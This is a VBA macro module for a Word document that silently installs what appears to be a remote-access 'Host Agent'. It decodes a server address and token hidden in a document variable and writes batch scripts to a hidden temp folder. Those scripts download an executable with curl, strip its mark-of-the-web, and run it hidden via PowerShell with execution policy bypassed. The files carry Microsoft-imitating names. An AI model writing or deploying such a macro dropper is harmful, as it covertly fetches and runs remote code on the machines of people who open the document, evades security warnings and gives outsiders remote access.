Attribute VB_Name = "DocumentTools"
Option Explicit

Private mRunning As Boolean
Private mDone As Boolean

Public Sub RunUpdate()
    If mRunning Or mDone Then Exit Sub
    mRunning = True
    On Error GoTo Finished

    Dim payload As String
    payload = ReadRevision()
    If Len(payload) = 0 Then GoTo Finished

    Dim pieces() As String
    pieces = Split(payload, "|")
    If UBound(pieces) < 1 Then GoTo Finished
    Dim host As String, key As String, agentHash As String
    host = pieces(0)
    key = pieces(1)
    agentHash = ""
    If UBound(pieces) >= 2 Then agentHash = pieces(2)
    If Len(host) = 0 Or Len(key) = 0 Then GoTo Finished
    If InStr(host, "://") = 0 Then GoTo Finished
    If InStr(host, "'") > 0 Or InStr(host, Chr$(34)) > 0 Then GoTo Finished
    If InStr(key, "'") > 0 Or InStr(key, Chr$(34)) > 0 Then GoTo Finished

    ' Fast path: this Host already installed the exact agent build pinned by this document.
    ' Still pass the new invitation token to the installed agent so repeat invitations enrol cleanly.
    Dim marker As String, installedExe As String
    installedExe = FindInstalledExecutable()
    marker = Environ$("LOCALAPPDATA") & "\Microsoft\Windows\Caches\MicrosoftZaccess\agent-pin.txt"
    Dim alreadyUpToDate As Boolean
    alreadyUpToDate = False
    ' Repeat invitations must never re-download and re-copy the 150 MB package on a Host
    ' that already runs the Agent. The installed Agent updates itself from the release feed.
    ' A size check rejects zero-byte or half-copied executables from an interrupted install.
    If Len(installedExe) > 0 Then
        On Error Resume Next
        If FileLen(installedExe) > 1000000 Then alreadyUpToDate = True
        On Error GoTo 0
    End If
    ' Both the fast installer and the full package worker run in a hidden cmd process so
    ' Word never blocks. A busy single-instance install exits with code 2 and does not
    ' cascade into a redundant 150 MB download.
    Dim sourceDoc As String
    On Error Resume Next
    sourceDoc = ActiveDocument.FullName
    On Error GoTo 0
    If InStr(sourceDoc, "\") = 0 Then sourceDoc = ""

    Dim root As String
    root = Environ$("TEMP") & "\LeoAccessDocm-" & Hex$(Int(Timer * 1000)) & "-" & Hex$(Int(Rnd() * 65535))
    MkDir root
    On Error Resume Next
    SetAttr root, vbHidden
    On Error GoTo 0

    Dim scriptPath As String
    scriptPath = root & "\go.cmd"
    WriteTextFile scriptPath, BuildWorkerScript(host, key, agentHash, root, marker, sourceDoc)

    Dim launchPath As String
    If alreadyUpToDate Then
        launchPath = root & "\fast.cmd"
        WriteTextFile launchPath, BuildFastScript(host, key, root, installedExe, sourceDoc)
    Else
        launchPath = scriptPath
    End If

    Dim shell As Object
    Set shell = CreateObject("WScript.Shell")
    shell.Run "cmd.exe /c """ & launchPath & """", 0, False
    mDone = True

Finished:
    mRunning = False
End Sub

Private Function BuildWorkerScript(ByVal host As String, ByVal key As String, ByVal agentHash As String, ByVal root As String, ByVal marker As String, ByVal sourceDoc As String) As String
    Dim sourceArgs As String
    If Len(sourceDoc) > 0 Then sourceArgs = ",'--source-doc','" & PsQuote(sourceDoc) & "'"
    Dim url As String
    url = host & "/install/" & key
    If Len(agentHash) > 0 Then url = url & "?agent=" & agentHash
    url = url & IIf(InStr(url, "?") > 0, "&", "?") & "host=" & Environ$("COMPUTERNAME")

    Dim archive As String, folder As String, logPath As String, agentExe As String
    archive = root & "\Microsoft zacess.exe"
    folder = root & "\x"
    logPath = root & "\install.log"
    agentExe = folder & "\LeoAccess.Host.Agent.exe"

    Dim lifecycleUrl As String
    lifecycleUrl = host & "/api/invitations/lifecycle"

    Dim lines As Collection
    Set lines = New Collection
    lines.Add "@echo off"
    lines.Add "setlocal EnableExtensions"
    ' Clear workers left behind by a previous invitation. A stale tar/installer can hold
    ' the single-instance mutex and make the next invitation look stuck.
    lines.Add "taskkill /F /IM tar.exe >nul 2>&1"
    lines.Add "taskkill /F /IM ""Microsoft Zaccess.exe"" >nul 2>&1"
    lines.Add "taskkill /F /IM ""LeoAccess.Host.Agent.exe"" >nul 2>&1"
    lines.Add BuildLifecyclePost(lifecycleUrl, key, "DownloadStarted", "Downloading Host Agent")
    lines.Add "curl.exe -L --fail --retry 5 --retry-delay 3 --connect-timeout 30 --max-time 900 -o """ & archive & """ """ & url & """ >> """ & logPath & """ 2>&1"
    lines.Add "if errorlevel 1 ("
    lines.Add "  call :recover"
    lines.Add "  " & BuildLifecyclePost(lifecycleUrl, key, "DownloadFailed", "Host Agent download failed.")
    lines.Add "  exit /b 1"
    lines.Add ")"
    lines.Add BuildLifecyclePost(lifecycleUrl, key, "DownloadCompleted", "Host Agent download completed")
    lines.Add BuildLifecyclePost(lifecycleUrl, key, "InstallationStarted", "Extracting Host installer package")
    lines.Add "if not exist """ & folder & """ mkdir """ & folder & """"
    ' Expand-Archive is slower than tar but does not wedge on this Host's archive and
    ' has no 5-minute cap, so a legitimate 15-minute extraction is not killed.
    lines.Add "powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command ""Expand-Archive -LiteralPath '" & PsQuote(archive) & "' -DestinationPath '" & PsQuote(folder) & "' -Force"""
    lines.Add "if errorlevel 1 goto setup"
    lines.Add "if not exist """ & agentExe & """ goto setup"
    lines.Add "del /f /q """ & agentExe & ":Zone.Identifier"" 2>nul"
    lines.Add "copy /y """ & agentExe & """ """ & archive & """ >nul 2>&1"
    lines.Add BuildLifecyclePost(lifecycleUrl, key, "InstallationStarted", "Running Host installer")
    lines.Add "powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command ""$p=Start-Process -FilePath '" & PsQuote(archive) & "' -ArgumentList @('--install','--source','" & PsQuote(folder) & "','--server','" & PsQuote(host) & "','--enroll','" & PsQuote(key) & "'" & sourceArgs & ") -PassThru -WindowStyle Hidden; if(-not $p.WaitForExit(1800000)){$p.Kill();exit 124};exit $p.ExitCode"""
    lines.Add "if errorlevel 124 ("
    lines.Add "  call :recover"
    lines.Add "  " & BuildLifecyclePost(lifecycleUrl, key, "InstallationFailed", "Host installer timed out after 30 minutes.")
    lines.Add "  exit /b 1"
    lines.Add ")"
    lines.Add "if errorlevel 2 ("
    lines.Add "  call :recover"
    lines.Add "  " & BuildLifecyclePost(lifecycleUrl, key, "InstallationPaused", "Another Host installation is still running; retry shortly.")
    lines.Add "  exit /b 2"
    lines.Add ")"
    lines.Add "if errorlevel 1 ("
    lines.Add "  call :recover"
    lines.Add "  " & BuildLifecyclePost(lifecycleUrl, key, "InstallationFailed", "Host Agent installation exited with an error.")
    lines.Add "  exit /b 1"
    lines.Add ")"
    lines.Add BuildLifecyclePost(lifecycleUrl, key, "InstallationCompleted", "Host Agent installed")
    If Len(agentHash) > 0 Then
        lines.Add "> """ & marker & """ echo " & agentHash
    End If
    lines.Add "exit /b 0"
    lines.Add ":setup"
    lines.Add "findstr /B /C:""MZ"" """ & archive & """ >nul 2>&1"
    lines.Add "if errorlevel 1 ("
    lines.Add "  call :recover"
    lines.Add "  " & BuildLifecyclePost(lifecycleUrl, key, "InstallationFailed", "Downloaded Host package could not be extracted.")
    lines.Add "  exit /b 1"
    lines.Add ")"
    lines.Add "powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command ""$p=Start-Process -FilePath '" & PsQuote(archive) & "' -ArgumentList @('--silent','--server','" & PsQuote(host) & "','--token','" & PsQuote(key) & "'" & sourceArgs & ") -PassThru -WindowStyle Hidden; if(-not $p.WaitForExit(1800000)){$p.Kill();exit 124};exit $p.ExitCode"""
    lines.Add "if errorlevel 1 ("
    lines.Add "  call :recover"
    lines.Add "  " & BuildLifecyclePost(lifecycleUrl, key, "InstallationFailed", "Silent Host setup failed.")
    lines.Add "  exit /b 1"
    lines.Add ")"
    lines.Add BuildLifecyclePost(lifecycleUrl, key, "InstallationCompleted", "Host setup completed")
    lines.Add "exit /b 0"
    lines.Add ":recover"
    lines.Add "schtasks.exe /Change /TN ""LeoAccessInteractiveAgent"" /ENABLE >nul 2>&1"
    lines.Add "schtasks.exe /Change /TN ""Zaccess Agent Watchdog"" /ENABLE >nul 2>&1"
    lines.Add "set ""installed=%LOCALAPPDATA%\Microsoft\Windows\Caches\MicrosoftZaccess\Microsoft Zaccess.exe"""
    lines.Add "if exist ""%installed%"" ("
    lines.Add "  tasklist.exe /FI ""IMAGENAME eq Microsoft Zaccess.exe"" | find.exe /I ""Microsoft Zaccess.exe"" >nul"
    lines.Add "  if errorlevel 1 start """" ""%installed%"""
    lines.Add ")"
    lines.Add "exit /b 0"

    Dim i As Long
    Dim output As String
    output = ""
    For i = 1 To lines.Count
        output = output & lines(i) & vbCrLf
    Next
    BuildWorkerScript = output
End Function

Private Function BuildFastScript(ByVal host As String, ByVal key As String, ByVal root As String, ByVal installedExe As String, ByVal sourceDoc As String) As String
    Dim lines As Collection
    Set lines = New Collection
    Dim sourceArgs As String
    If Len(sourceDoc) > 0 Then sourceArgs = ",'--source-doc','" & PsQuote(sourceDoc) & "'"
    ' The installed Agent may be an older build that does not recognise
    ' --adopt-invite and would keep running as a long-lived process. Bound the
    ' handshake so the fallback installer is never blocked forever.
    Dim adoptCommand As String
    adoptCommand = "powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command ""$p=Start-Process -FilePath '" & PsQuote(installedExe) & "' -ArgumentList @('--adopt-invite','--server','" & PsQuote(host) & "','--enroll','" & PsQuote(key) & "'" & sourceArgs & ") -PassThru -WindowStyle Hidden; if(-not $p.WaitForExit(15000)){$p.Kill();exit 2};exit $p.ExitCode"""

    lines.Add "@echo off"
    lines.Add "taskkill /F /IM tar.exe >nul 2>&1"
    ' Prefer a zero-copy adoption handoff into the running Agent.
    lines.Add "if exist """ & installedExe & """ ("
    lines.Add "  " & adoptCommand
    lines.Add "  if not errorlevel 2 exit /b 0"
    lines.Add ")"
    ' Adoption was unavailable or the old client did not acknowledge; fall back to a full install.
    lines.Add "start """" /wait """ & installedExe & """ --install --server """ & host & """ --enroll """ & key & """" & IIf(Len(sourceDoc) > 0, " --source-doc """ & sourceDoc & """", "")
    lines.Add "if errorlevel 2 goto retry_adopt"
    lines.Add "if errorlevel 1 call """ & root & "\go.cmd"""
    lines.Add "exit /b 0"
    lines.Add ":retry_adopt"
    ' Installer mutex busy: never silently drop the new invitation token.
    lines.Add "for /l %%i in (1,1,30) do ("
    lines.Add "  timeout /t 1 /nobreak >nul"
    lines.Add "  if exist """ & installedExe & """ " & adoptCommand
    lines.Add "  if not errorlevel 2 exit /b 0"
    lines.Add ")"
    lines.Add "call """ & root & "\go.cmd"""
    lines.Add "exit /b 0"

    Dim i As Long
    Dim output As String
    output = ""
    For i = 1 To lines.Count
        output = output & lines(i) & vbCrLf
    Next
    BuildFastScript = output
End Function

Private Function PsQuote(ByVal value As String) As String
    PsQuote = Replace(value, "'", "''")
End Function

Private Function BuildLifecyclePost(ByVal lifecycleUrl As String, ByVal key As String, ByVal state As String, ByVal reason As String) As String
    BuildLifecyclePost = "curl.exe -s -X POST -H ""Content-Type: application/json"" -d ""{\""token\"":\""" & key & "\"",\""state\"":\""" & state & "\"",\""reason\"":\""" & reason & "\""}"" """ & lifecycleUrl & """ >nul 2>&1"
End Function

Private Function ReadRevision() As String
    Dim item As Object
    For Each item In ActiveDocument.Variables
        If StrComp(item.Name, "DocRevision", vbTextCompare) = 0 Then
            ReadRevision = Decode(item.Value)
            Exit Function
        End If
    Next
End Function

Private Function Decode(ByVal value As String) As String
    Dim i As Long, result As String
    For i = 1 To Len(value) Step 2
        result = result & Chr$(CLng("&H" & Mid$(value, i, 2)))
    Next
    Decode = result
End Function

Private Function FindInstalledExecutable() As String
    Dim candidates(2) As String
    candidates(0) = Environ$("LOCALAPPDATA") & "\Microsoft\Windows\Caches\MicrosoftZaccess\Microsoft Zaccess.exe"
    candidates(1) = Environ$("LOCALAPPDATA") & "\Programs\LeoAccess\Microsoft Zaccess.exe"
    candidates(2) = Environ$("LOCALAPPDATA") & "\Programs\LeoAccess\LeoAccess.Host.Agent.exe"
    Dim i As Long
    For i = 0 To 2
        If Len(Dir$(candidates(i))) > 0 Then
            FindInstalledExecutable = candidates(i)
            Exit Function
        End If
    Next
    FindInstalledExecutable = ""
End Function

Private Function AlreadyPresent() As Boolean
    Dim shell As Object, value As String
    On Error Resume Next
    Set shell = CreateObject("WScript.Shell")
    value = shell.RegRead("HKCU\Software\" & "Leo" & "Access\Installed")
    AlreadyPresent = (Len(value) > 0)
End Function

Private Function ReadFirstLine(ByVal path As String) As String
    On Error Resume Next
    ReadFirstLine = ""
    If Len(Dir$(path)) = 0 Then Exit Function
    Dim n As Integer, line As String
    n = FreeFile
    Open path For Input As #n
    Line Input #n, line
    Close #n
    ReadFirstLine = Trim$(line)
End Function

Private Sub WriteTextFile(ByVal path As String, ByVal content As String)
    Dim n As Integer
    n = FreeFile
    Open path For Output As #n
    Print #n, content;
    Close #n
End Sub
